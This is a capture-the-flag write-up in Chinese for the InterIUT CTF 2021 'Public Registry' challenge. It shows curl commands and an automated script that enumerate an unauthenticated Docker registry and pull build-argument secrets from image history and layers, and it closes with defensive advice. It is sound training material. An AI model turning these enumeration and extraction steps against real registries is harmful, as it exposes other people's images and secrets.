# Public Registry Writeup

## 题目信息
- 比赛：InterIUT CTF 2021
- 类别：web, cloud
- 分值：0
- 作者：ENSIBS

## 题目描述
Un registry Docker public expose une image. Extrayez l'image du registry pour trouver le flag caché à l'intérieur.

一个公开的 Docker Registry 暴露了一个镜像。从 registry 中提取镜像，找到隐藏在其中的 flag。

靶机运行 `registry:2`（官方 Docker Distribution registry v2），监听 5000 端口。

## 解题思路

### 核心原理
Docker Registry v2 API 默认无需认证即可枚举和下载镜像。镜像的 **config blob**（配置文件）中包含完整的 `history` 字段，记录了构建镜像时每一条 Dockerfile 指令。关键在于：**`ARG` 构建参数的最终值会被明文写入镜像 config 的 history 中**。如果构建时用 `ARG FLAG=***REDACTED***` 传递 flag，这个值会被永久保存在镜像元数据里，任何能访问 registry 的人都能读到。此外，flag 也被写入镜像文件系统中的 `/FLAG` 文件，存在于某个 layer blob 里。

因此有两条路径获取 flag：
- **快速路径（推荐）**：只下载 config blob，直接从 `history` 字段读取 `ARG` 泄露的 flag。
- **完整路径**：下载所有 layer blob 并解压，在文件系统中找到 `/FLAG` 文件。

### Step 1: 确认 Docker Registry v2 服务

向 registry 根端点发请求，确认服务类型和 API 版本：

```bash
curl -s http://target:5000/v2/
```

返回 `{}` 且 HTTP 头包含 `Docker-Distribution-API-Version: registry/2.0`，确认这是一个 Docker Registry v2 实例（无认证）。

### Step 2: 列出所有镜像仓库 (repositories)

```bash
curl -s http://target:5000/v2/_catalog
```

返回：
```json
{"repositories":["nyanflag"]}
```

发现仓库 `nyanflag`。

### Step 3: 列出镜像标签 (tags)

```bash
curl -s http://target:5000/v2/nyanflag/tags/list
```

返回：
```json
{"name":"nyanflag","tags":["latest"]}
```

只有一个标签 `latest`。

### Step 4: 获取 manifest（清单）

manifest 指向镜像的 config blob 和各 layer blob：

```bash
curl -s http://target:5000/v2/nyanflag/manifests/latest \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json'
```

返回（digest 已脱敏）：
```json
{
   "schemaVersion": 2,
   "config": {
      "mediaType": "application/vnd.docker.container.image.v1+json",
      "size": 2478,
      "digest": "sha256:***REDACTED***"
   },
   "layers": [
      { "size": 2797541, "digest": "sha256:***REDACTED***" },
      { "size": 2570170, "digest": "sha256:***REDACTED***" },
      { "size": 148,      "digest": "sha256:***REDACTED***" },
      { "size": 200,      "digest": "sha256:***REDACTED***" }
   ]
}
```

注意 config 大小仅 2478 字节，几个 layer 中也有 148 和 200 字节的小 layer（很可能是 flag 文件和 entrypoint 脚本）。

### Step 5: 下载 config blob（快速获取 flag）

这是最关键的步骤。下载 config blob 即可看到构建历史中泄露的 flag：

```bash
curl -s http://target:5000/v2/nyanflag/blobs/sha256:<config-digest>
```

返回的 JSON 中 `history` 字段记录了每条构建指令。其中能看到 `ARG FLAG` 的解析值被明文写入：

```json
{
  "history": [
    { "created_by": "/bin/sh -c #(nop) ADD file:... in / " },
    { "created_by": "/bin/sh -c #(nop)  ARG FLAG", "empty_layer": true },
    { "created_by": "|1 FLAG=***REDACTED*** /bin/sh -c apk add --update nyancat bash" },
    { "created_by": "|1 FLAG=***REDACTED*** /bin/sh -c echo \"${FLAG}\" > /FLAG" },
    { "created_by": "/bin/sh -c #(nop) ADD file:... in / " },
    { "created_by": "/bin/sh -c #(nop)  ENTRYPOINT [\"bash\" \"-c\" \"/entrypoint.sh\"]", "empty_layer": true }
  ]
}
```

在 `|1 FLAG=***REDACTED***` 这段里直接读出 flag 值。

> **漏洞要点**：Docker `ARG` 指令的值在构建完成后会被写进镜像 config 的 `history.created_by` 字段。即使 ARG 没有被 `ENV` 固化，它的值也保留在元数据中。将含敏感 ARG 的镜像推送到公开 registry 等于泄露 secret。正确做法是使用 `--secret` 挂载或 BuildKit secrets，避免 ARG 传递敏感数据。

### Step 5（替代）: 下载 layer blob 并提取 /FLAG 文件

如果不从 config 读取，也可以下载最小的 layer（148 字节那个），解压后得到 `/FLAG` 文件：

```bash
# 下载最小 layer（从 manifest 中 size=148 的那个）
curl -s -L http://target:5000/v2/nyanflag/blobs/sha256:<small-layer-digest> -o layer.tar

# 查看内容
tar -tf layer.tar
# FLAG

# 解压并读取
mkdir extracted && tar -xf layer.tar -C extracted
cat extracted/FLAG
# ***REDACTED***
```

另一个 200 字节的 layer 解压后是 `/entrypoint.sh`：
```bash
#!/bin/bash
set -e
if [ -t 0 ] ; then
    /usr/bin/nyancat
else
    echo "N'oubliez pas l'argument -it ;)"
fi
```

（这只是个 nyancat 彩蛋，与 flag 无直接关系。）

### 一键脚本（自动化解法）

```bash
#!/bin/bash
REG="http://target:5000"

# 1. 枚举仓库
repo=$(curl -s $REG/v2/_catalog | python3 -c "import sys,json;print(json.load(sys.stdin)['repositories'][0])")

# 2. 枚举标签
tag=$(curl -s $REG/v2/$repo/tags/list | python3 -c "import sys,json;print(json.load(sys.stdin)['tags'][0])")

# 3. 取 manifest，拿到 config digest
config_digest=$(curl -s $REG/v2/$repo/manifests/$tag \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  | python3 -c "import sys,json;print(json.load(sys.stdin)['config']['digest'])")

# 4. 下载 config blob，从 history 提取 ARG FLAG 的值
curl -s $REG/v2/$repo/blobs/$config_digest \
  | python3 -c "import sys,json,re;h=json.load(sys.stdin)['history'];[print(re.search(r'FLAG=([^\s]+)',c['created_by']).group(1)) for c in h if 'FLAG=' in c.get('created_by','')]" \
  | head -1
```

输出即为 flag（格式 `ENSIBS{***REDACTED***}`）。

## 使用 docker 客户端的解法

如果环境里有 docker 客户端，可以直接 pull 并检查：

```bash
# 标记 registry 为 insecure（HTTP）
docker pull target:5000/nyanflag:latest

# 查看构建历史，ARG 值会显示出来
docker history target:5000/nyanflag:latest --no-trunc

# 或者运行容器读取文件
docker run --rm target:5000/nyanflag:latest cat /FLAG
```

## 关键技巧总结

1. **Docker Registry v2 API 枚举顺序**：`/v2/` → `/v2/_catalog` → `/v2/<repo>/tags/list` → `/v2/<repo>/manifests/<tag>` → `/v2/<repo>/blobs/<digest>`
2. **ARG 泄露**：`ARG` 变量值保存在镜像 config 的 `history` 字段，是 Docker 镜像中常见的 secret 泄露点。优先下载 config blob（通常只有几 KB）。
3. **小 layer 优先**：manifest 中 size 很小（百字节级）的 layer 通常是 `RUN echo ... > file` 或 `COPY` 产生的小文件，极可能含 flag，优先解压检查。
4. **无需认证**：默认 `registry:2` 不启用认证，任何人可枚举和拉取镜像。生产环境必须配置 TLS + Basic Auth 或 bearer token。

## 参考链接
- HackTricks: 5000 - Pentesting Docker Registry — https://hacktricks.wiki/en/network-services-pentesting/5000-pentesting-docker-registry.html
- CNCF Distribution HTTP API V2 — https://distribution.github.io/distribution/spec/api/
- DockerRegistryGrabber 工具 — https://github.com/Syzik/DockerRegistryGrabber